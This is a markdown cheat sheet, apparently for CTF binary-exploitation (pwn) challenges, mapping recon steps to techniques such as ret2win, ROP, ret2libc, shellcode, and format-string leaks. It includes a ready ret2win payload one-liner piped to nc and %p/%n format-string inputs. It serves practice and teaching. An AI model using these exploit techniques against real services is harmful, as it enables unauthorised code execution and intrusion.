# Path: binary (pwn)

Use when: a binary + `nc host port`. Category: [10-pwn](../10-pwn/README.md), tools: [pwntools-gdb](../tools/pwntools-gdb.md).

## 1. Recon the binary (2 min)
```bash
file vuln; checksec --file=vuln
strings vuln | grep -iE 'flag|win|/bin/sh|cat '
nm vuln | grep -iE ' T (win|flag|shell|secret)'      # or: objdump -d vuln | grep '>:'
```
| You see | Go |
|---|---|
| a `win`/`flag`/`shell` function | target address → §3 |
| `gets`, `scanf("%s")`, `strcpy`, `read(0,buf,0x200)` into a small buf | overflow → §2 |
| `printf(buf)` with your input | format string → §5 |
| no source, stripped | `ghidra`/`objdump -d` the input function; same questions |
Note: [binary-recon](../10-pwn/binary-recon.md)

## 2. Crash it, find the offset
```bash
python3 -c "print('A'*300)" | ./vuln            # Segmentation fault?
```
| You see | Go |
|---|---|
| segfault | `cyclic 300` → crash in gdb → `cyclic -l <rsp value>` = **offset** (pwn1: 72) |
| no crash | input bounded → format string (§5) or logic (negative size, signed compare) |

## 3. Pick the technique from `checksec`
| Situation | Technique |
|---|---|
| no canary, no PIE, `win()` exists | ret2win: `'A'*offset + p64(win)` → `python scripts/pwn/ret2win.py ./vuln HOST PORT --offset 72`, or no pwntools: `python3 -c 'import sys,struct;sys.stdout.buffer.write(b"A"*72+struct.pack("<Q",0x401196)+b"\n")' \| nc HOST PORT` (win address from `objdump -d vuln \| grep win`) ([ret2win](../10-pwn/ret2win.md)) |
| crash inside `system`/`movaps` | stack alignment: add a `ret` gadget first (`--align`) |
| `win(arg)` needs an argument | `pop rdi; ret` + arg + win ([rop-basics](../10-pwn/rop-basics.md)) |
| no win, NX on | ret2libc: leak `puts@got` → libc base → `system("/bin/sh")` ([rop-basics §ret2libc](../10-pwn/rop-basics.md#ret2libc)) |
| NX off | shellcode on the stack ([rop-basics §shellcode](../10-pwn/rop-basics.md#shellcode)) |
| canary on | leak it first (§5), then overflow keeping it |
| PIE on | leak a code address first (§5 / partial overwrite) |

## 4. Remote
Works locally, not remote → check the prompt text you wait for (`--prompt`), newline handling,
alignment, and that offsets match the **remote** binary. Shell → `cat flag*`.

## 5. Format string
`%p.%p.%p…` → leaked stack values; `AAAA%6$p` → find your offset; `%n` writes → [format-string](../10-pwn/format-string.md).
| Leak shows | Use |
|---|---|
| the flag string bytes (hex, little-endian) | decode → done |
| a canary (ends in `00`) | §3 canary |
| code/libc addresses | defeat PIE/ASLR → §3 |
